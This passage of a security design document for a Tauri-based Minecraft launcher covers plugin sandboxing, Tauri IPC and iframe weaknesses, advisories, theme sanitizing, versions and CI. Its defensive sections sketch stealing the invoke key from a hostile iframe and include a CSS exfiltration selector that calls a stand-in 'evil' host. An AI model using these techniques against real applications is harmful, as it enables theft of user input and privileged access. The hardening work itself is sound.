- **New**: Aternos has an official launcher integration, but only with the **Dawn** launcher: status, start/stop, create, autostart on join. Its help center calls Dawn "the official Aternos Minecraft launcher" and says Aternos "has partnered" with the team. VERIFIED ([article 1007](https://support.aternos.org/en/1007-aternos-integration-in-the-dawn-launcher), [article 1053](https://support.aternos.org/en/1053-start-your-server-automatically-with-dawn-launcher)). No public API was found. So integration exists by partnership, not by scraping: ask Aternos if wanted.

What Pumice may do: an "Open Aternos" button to <https://aternos.org/servers/> in the **system browser**; let the user save their server address; show status with the standard Minecraft server-list ping to that address, at a modest rate and only while visible. The ping is the public game protocol, not the website, but Aternos has not approved it explicitly: UNVERIFIED as a ToS reading.

For automation, point users to **exaroton**, the paid host by the same company. sleeyax's README recommends it. It has an official API: UNVERIFIED here.

---

## 6. Plugin system security

### 6.1 What Tauri 2 really does with iframes (2.13.1 source)

All VERIFIED (source-read), [tauri](https://github.com/tauri-apps/tauri) `dev` at 2.13.1 and [wry](https://github.com/tauri-apps/wry) 0.58.2.

1. Tauri marks its IPC scripts main-frame-only, **but on Windows wry injects every initialization script into subframes regardless**. wry's docs: "Windows: scripts are always injected into subframes regardless of this option." So `window.__TAURI_INTERNALS__` exists in every iframe on Windows.
2. Those scripts carry the per-run **invoke key**. A hostile iframe on Windows can replace its own `fetch`/`Headers` and call `invoke` to read it. (Derived; not run.)
3. Any scheme registered with `register_uri_scheme_protocol` is treated as **`Origin::Local`** (`is_local_url`). A plugin page served from `pumice-plugin://` with a normal origin would have the same standing as our own frontend.
4. The app's own `#[tauri::command]`s are **not** ACL-checked for local origins unless an app manifest is declared in `build.rs` (`AppManifest::commands`).
5. What saves a sandboxed iframe: without `allow-same-origin`, its `Origin` header is `null`; the IPC handler needs a parseable URL and rejects it. The fallback `window.ipc.postMessage` is only received from the **top-level** document in WebView2 ([docs](https://learn.microsoft.com/en-us/microsoft-edge/webview2/reference/win32/icorewebview2#add_webmessagereceived)), and wry registers no per-frame handler.
6. On Linux and Android, Tauri cannot tell an iframe's request from the window's ([docs](https://v2.tauri.app/security/capabilities/)). There the invoke key is the only barrier, so never use `initialization_script_for_all_frames` / `js_init_script_on_all_frames`.

### 6.2 Advisories

VERIFIED ([list](https://github.com/tauri-apps/tauri/security/advisories)):

| ID | Issue | Fixed |
|---|---|---|
| CVE-2026-155318 (high, 2026-09-26) | Any webview with `invoke` could read other webviews' queued channel data by guessing IDs | 2.11.6 |
| CVE-2026-42184 (2026-05-06) | `http://<scheme>.evil.com` accepted as local on Windows/Android | 2.11.1 |
| CVE-2024-35222 | iframes bypassed origin checks; introduced the invoke key | 2.0.0-beta.20 |
| GHSA-9g54-6x48-9vpw (2026-08-31) | `tauri-plugin-fs` default permission hardening | 2.5.2 |
| CVE-2025-31477 (high) | `tauri-plugin-shell` `open` scope | 2.2.1 |

Minimum: `tauri >= 2.11.6`. Use 2.13.1. Run `cargo audit` in CI.

### 6.3 Options

| Option | Isolation | Verdict |
|---|---|---|
| Plugin JS in the main webview | none: it can call `invoke` as us | **Reject** |
| Sandboxed iframe, null origin | good; see 6.1 | UI panels only |
| Same-origin Web Worker | no DOM, but shares our origin and storage | Reject |
| Extra window / child webview per plugin | own label and capability, extra processes; child webviews need Tauri's `unstable` feature | Rare, heavy panels |
| **QuickJS in Rust** (`rquickjs` 0.15.0, MIT) | no ambient I/O; `set_memory_limit`, `set_max_stack_size`, `set_interrupt_handler` | **Plugin logic** |
| `wasmtime` 52.0.1 | strongest, but heavier and harder for authors; MSRV 1.98 | Later, if needed |

Versions and limit functions VERIFIED (crates.io, crate source).

### 6.4 Recommended design

**Point to settle with the brief.** "Enforced by the launcher, sandboxing is not a substitute" is right, but enforcement needs to know *who* is calling. If plugin code shares the main webview's realm, Rust sees only "the main window" and the manifest becomes advisory. So the isolated runtime is not a replacement for permissions; it is what makes them enforceable.

**Primary: capability checks in Rust**

- `plugin.json`: `id`, `version`, `apiVersion`, `entry`, `permissions[]`. Permissions are specific: `instances:read`, `instances:write`, `net:https://api.example.com`, `fs:instance/mods:read`, `ui:panel`, `notifications`.
- Never grantable: tokens, vault, account credentials, process spawn, raw filesystem, arbitrary JVM arguments or Java path (these equal code execution).
- Install shows plain-language permissions and requires approval. Rust stores the grant with plugin ID, version, SHA-256 and approved permissions. An update that adds permissions stays disabled until re-approved. Changed files on disk = disabled.
- Each plugin gets its own QuickJS runtime. Host functions are Rust closures that **capture a `PluginContext { id, grants }`**. The plugin never passes its own ID, so it cannot claim another's.
- Every host function calls `ctx.require(Permission::X)?` first, then validates arguments. Paths: canonicalize, then check containment. Network: Rust makes the request, HTTPS only, host allowlist checked again on **each redirect**, private/loopback addresses blocked, size and time limits.
- Limits: memory, stack, CPU through the interrupt handler, calls per second. Kill and disable on abuse. Audit log per plugin.

**UI**: prefer declarative UI (plugin returns a JSON tree, launcher renders its own components). Custom HTML only with `ui:panel`:

```html
<iframe sandbox="allow-scripts" src="pumice-plugin://<id>/panel.html"></iframe>
```

- Never add `allow-same-origin`, `allow-top-navigation*`, `allow-popups`, `allow-forms`, `allow-modals`.
- The protocol handler always sends `Content-Security-Policy: sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:`. The `sandbox` directive forces a null origin even if the page is opened some other way. It works only as a header, not in `<meta>`. VERIFIED ([MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/sandbox)).
- Serve **one self-contained HTML file**, scripts inlined. Tauri documents that external files do not load correctly in sandboxed iframes on Windows and ES modules fail. VERIFIED ([isolation docs](https://v2.tauri.app/concept/inter-process-communication/isolation/)). `srcdoc` is not a good substitute: it inherits our CSP, which blocks inline scripts. UNVERIFIED.
- Messages: transfer a `MessagePort` at load and bind it to the plugin ID. For `window.onmessage`, check `event.source`; `event.origin` is just `"null"`. The host page forwards to one Rust command, `plugin_ui_message(session, payload)`, which goes to that plugin's QuickJS runtime. The panel has no more rights than its plugin.

**Defense in depth in our own app**

- `build.rs`: declare all commands with `AppManifest::commands`, so 6.1 point 4 no longer applies. Capability files name exact windows and commands; no `*`; no `remote` section.
- App CSP: `default-src 'self'; script-src 'self'; connect-src ipc: http://ipc.localhost; frame-src pumice-plugin: http://pumice-plugin.localhost; object-src 'none'; base-uri 'none'; form-action 'none'`.
- `freezePrototype: true`, `withGlobalTauri: false`, no `shell` plugin, no JS-facing `fs` or `http` plugin. Do file and network work in our own commands.
- Isolation pattern: aimed at compromised npm dependencies, not plugins. Optional; costs AES-GCM per message.
- `removeUnusedCommands` does not account for ACLs added at runtime. VERIFIED ([docs](https://v2.tauri.app/concept/size/)).

**Required regression test** (none of 6.1 was exercised at runtime here): in CI on Windows, macOS and Linux, load a hostile panel that tries `__TAURI_INTERNALS__.invoke`, a hooked `fetch` to steal the invoke key, a direct `fetch('http://ipc.localhost/...')` with it, `window.ipc.postMessage`, `parent.document`, and navigating itself. All must fail.

### 6.5 Signing the plugin index

- Minisign (Ed25519): `minisign-verify` 0.3.2 in the app, `minisign` 0.11.0 or the CLI in CI. VERIFIED versions. The same format is used by Tauri's updater.
- Publish `index.json` + `index.json.minisig`. The index holds each plugin's version, URL, size, **SHA-256** and declared permissions. Verify the signature, then the hash, then that the package manifest matches the index.
- Include `serial` (monotonic) and `expires`, to stop replay of an old signed index with a vulnerable version. Keep a revocation list in it.
- Embed two public keys (current, next) for rotation. **Do not reuse the updater key**; keep the private key offline or in a protected CI environment.
- A signature proves origin, not safety. Sideloaded plugins: allowed behind a developer setting, marked "unverified", same Rust checks.

---

## 7. User themes (CSS)

### 7.1 Risks

- **Exfiltration**: `input[value^="a"] { background: url(https://evil/a) }`, `@font-face` with `unicode-range`, `@import` chains. Needs an outgoing request.
- **UI deception**: overlays, hiding the permission list, moving "Cancel" onto "Allow", replacing text through `content`.
- **Tracking**: any remote URL reveals IP and usage. **Denial of service**: unreadable UI, heavy filters.

General web-security knowledge: UNVERIFIED individually. Design for all of them.

### 7.2 Recommendation

**Tier 1, default and the only kind in the gallery: tokens.** A JSON file with a fixed list of keys (colors, radius, spacing, font choice from bundled fonts, optional local background image). Parse each value by type in Rust and generate the CSS ourselves. No user text reaches the stylesheet.

**Tier 2, "Custom CSS", off by default, local files only, with a warning.** Sanitize in Rust with `lightningcss` (`1.0.0-alpha.72`, MPL-2.0; still alpha, so pin exactly; use `default-features = false`). VERIFIED version, rule types and `Visitor` API.

- Parse without error recovery and output the **re-serialized** AST, never the original text.
- Rule allowlist: `Style`, `Media`, `Supports`, `Keyframes`, `Container`, `LayerBlock`, `Nesting`. Reject everything else, including `Import`, `FontFace`, `Namespace`, `MozDocument`, `Unknown`, `Custom`.
- Reject every URL (`visit_url` returns an error). Also walk unparsed values and custom properties for `url(`, `src(`, `image-set(` and `image(` with **string** arguments, which are not URL tokens.
- Reject attribute selectors on `value`, `href`, `src`, `data-*`. Reject selectors that target protected UI.
- Reject `position: fixed`, large `z-index`, `pointer-events`, `content` with strings; or restrict to a property allowlist.
- Cap file size and rule count.

**CSP is the real barrier against exfiltration**, because it does not depend on the sanitizer:

```
img-src 'self' asset: http://asset.localhost data: blob:; font-src 'self'; style-src 'self'; connect-src ipc: http://ipc.localhost
```

That means **no remote hosts in `img-src`**: fetch Modrinth/CurseForge icons in Rust, cache them, and serve them locally. This also helps offline use and startup.

Tauri adds nonces to `style-src`, which makes `'unsafe-inline'` ineffective, and runtime `<style>` tags are then blocked in built apps. VERIFIED ([docs](https://v2.tauri.app/security/csp/)). Check inline-style UI libraries early. Apply themes with `document.adoptedStyleSheets`, which should work under this CSP and ignores `@import`: UNVERIFIED on WebKitGTK.

**Protected UI**: plugin permission prompts, sign-in, delete confirmations and download consent must not be themeable. Use native dialogs or a separate window that never loads theme CSS. Provide a safe-mode start (`--safe-mode`, or holding Shift) that disables themes and plugins.

---

## 8. Tauri 2 today

### 8.1 Versions

VERIFIED on crates.io / npm, 2026-12-27.

| Rust crate | Version | npm | Version |
|---|---|---|---|
| `tauri` | **2.13.1** (MSRV 1.92) | `@tauri-apps/api` | 2.13.0 |
| `tauri-build` | 2.8.1 | `@tauri-apps/cli` | 2.13.1 |
| `tauri-plugin-dialog` | 2.9.0 (MSRV 1.94) | `plugin-dialog` | 2.9.0 |
| `tauri-plugin-opener` | 2.7.3 | `plugin-opener` | 2.7.3 |
| `tauri-plugin-shell` | 2.6.0 | `plugin-shell` | 2.6.0 |
| `tauri-plugin-single-instance` | 2.5.5 | (none needed) | |
| `tauri-plugin-updater` | 2.14.1 | `plugin-updater` | 2.14.1 |
| `tauri-plugin-deep-link` | 2.6.3 | `plugin-deep-link` | 2.6.3 |
| `tauri-plugin-window-state` | 2.5.1 (MSRV 1.94) | `plugin-window-state` | 2.5.1 |
| `tauri-plugin-fs` / `-http` | 2.8.0 / 2.10.0 | same | same |
| `tauri-plugin-store` / `-log` | 2.5.1 / 2.10.2 | `plugin-store` | 2.5.1 |
| `tauri-plugin-os` / `-process` | 2.4.0 / 2.4.0 | same | same |
| `wry` / `tao` | 0.58.2 / 0.38.0 | | |

- Rust stable is **1.101.0** (2026-12-22). VERIFIED. Tauri's MSRV policy is stable minus 3.
- **Tauri 3 is in alpha** (`3.0.0-alpha.7`, npm tag `next`): runtime-specific APIs move out of `tauri`, optional CEF runtime (`tauri-runtime-cef`). VERIFIED. Stay on 2.13.x and keep webview-specific code in one module.
- 2.12 dropped official **Windows 7** support. 2.13 updated the GTK bindings and added a `pacman` bundle target, which is part of `"all"`. VERIFIED ([2.12](https://v2.tauri.app/blog/tauri-2.12/), [2.13](https://v2.tauri.app/blog/tauri-2.13/)).
- Use `opener` for links and folders, not `shell`. Restrict its URLs to `https:`.
- `single-instance` must be the **first** plugin registered. VERIFIED ([docs](https://v2.tauri.app/plugin/single-instance/)).

### 8.2 Startup and memory

- Create the main window with `"visible": false` and call `show()` after the first paint. Set `backgroundColor` to the theme color. Add a Rust-side timeout that shows the window anyway, or a frontend crash leaves an invisible app. `visible` and `create: false` VERIFIED in the config schema; the timeout is our recommendation.
- Microsoft: avoid WebView2 for splash screens, keep the user data folder on a fast local disk, avoid extra WebView2 instances, share one environment, use the Evergreen runtime. VERIFIED ([docs](https://learn.microsoft.com/en-us/microsoft-edge/webview2/concepts/performance)). So: **one webview**, no splash window, dialogs inside the main window (except protected prompts).
- **Do not ship WebView2 browser flags.** Microsoft says production apps should not use them. VERIFIED ([docs](https://learn.microsoft.com/en-us/microsoft-edge/webview2/concepts/webview-features-flags)). Setting `additionalBrowserArgs` also **replaces** wry's defaults (`--disable-features=msWebOOUI,msPdfOOUI,msSmartScreenProtection`), and windows with different arguments need different data directories. VERIFIED (schema).
- While the game runs: hide the window or close the webview and keep the Rust process. Recreating the webview costs a cold start. Measure both. UNVERIFIED figures.
- In Rust: do no network or disk scans in `setup()`; show cached state first.

Release profile, VERIFIED ([docs](https://v2.tauri.app/concept/size/)):

```toml
[profile.release]
codegen-units = 1
lto = true
opt-level = "s"      # try 3 if hashing/extraction is slow
panic = "abort"
strip = true
trim-paths = "all"   # needs Rust 1.101+
```

`panic = "abort"` means a panic in any thread or plugin host function kills the launcher. Since we host plugins, use `panic = "unwind"` (the default) if we rely on `catch_unwind`.

### 8.3 Bundles and CI

Targets: `nsis`, `msi`, `app`, `dmg`, `deb`, `rpm`, `appimage`, `pacman`. VERIFIED (schema). `.msi` can only be built on Windows. On ARM64 the NSIS installer is x86 (emulated), the app is native. VERIFIED ([docs](https://v2.tauri.app/distribute/windows-installer/)).

Standard GitHub runners, free for public repos, VERIFIED ([docs](https://docs.github.com/en/actions/reference/runners/github-hosted-runners)):

- Linux ARM64: `ubuntu-22.04-arm`, `ubuntu-24.04-arm`, `ubuntu-26.04-arm`
- Windows ARM64: `windows-11-arm`, `windows-11-vs2026-arm`
- macOS: `macos-latest` (Apple silicon); Intel: `macos-15-intel`, `macos-26-intel`

```yaml
strategy:
  fail-fast: false
  matrix:
    include:
      - { os: windows-latest,   args: "--bundles nsis" }
      - { os: windows-11-arm,   args: "--bundles nsis" }
      - { os: macos-latest,     args: "--target universal-apple-darwin" }
      - { os: ubuntu-22.04,     args: "--bundles deb,rpm,appimage" }
      - { os: ubuntu-22.04-arm, args: "--bundles deb,rpm,appimage" }
```

- Build Linux on **22.04** for older glibc compatibility. Dependencies: `libwebkit2gtk-4.1-dev libappindicator3-dev librsvg2-dev patchelf xdg-utils`. VERIFIED ([docs](https://v2.tauri.app/distribute/pipelines/github/)).
- `universal-apple-darwin` needs both Rust targets installed.
- `tauri-apps/tauri-action@v1`, `actions/checkout@v7`, `actions/setup-node@v6` are what the docs use. Pin third-party actions by commit SHA.
- Whether the Windows ARM64 job passes with our dependency set: UNVERIFIED. Cross-compiling with `--target aarch64-pc-windows-msvc` on `windows-latest` is the fallback.

### 8.4 Unsigned builds and updates

- **Windows, unsigned**: SmartScreen warning on browser downloads. **Smart App Control** on Windows 11 blocks unknown unsigned apps completely, with no per-app exception. EV certificates no longer give instant reputation (since 2024). VERIFIED ([docs](https://v2.tauri.app/distribute/sign/windows/)).
- **macOS, no Apple account**: set `"signingIdentity": "-"` (ad-hoc). Required on Apple silicon, avoids "damaged" errors; users must still allow the app in Privacy & Security. VERIFIED ([docs](https://v2.tauri.app/distribute/sign/macos/)).
- **Updater**: its minisign-style signature is mandatory and cannot be disabled; it is separate from OS signing and free. `TAURI_SIGNING_PRIVATE_KEY` must be a real environment variable, `.env` does not work. **Losing the key means existing installs can never update.** VERIFIED ([docs](https://v2.tauri.app/plugin/updater/)). Back it up offline.
- Publish SHA-256 sums and GitHub artifact attestations with each release.

---

## 9. Open items

| Item | How to close it |
|---|---|
| Real approval time and acceptance | Submit the form |
| JSON skin POST with a valid token | One test after approval (multipart is the default regardless) |
| Offline skin pack in game | Launch 1.8.9, 1.16.5, 1.20.1, 26.4.1 with an offline profile |
| Hostile-iframe tests | 6.4 regression test on all three OSes |
| Whether a playit agent key can create tunnels | Test with an account. The request format is accepted up to the check of the key |
| Token sizes against the Windows limit | Moot with envelope encryption |
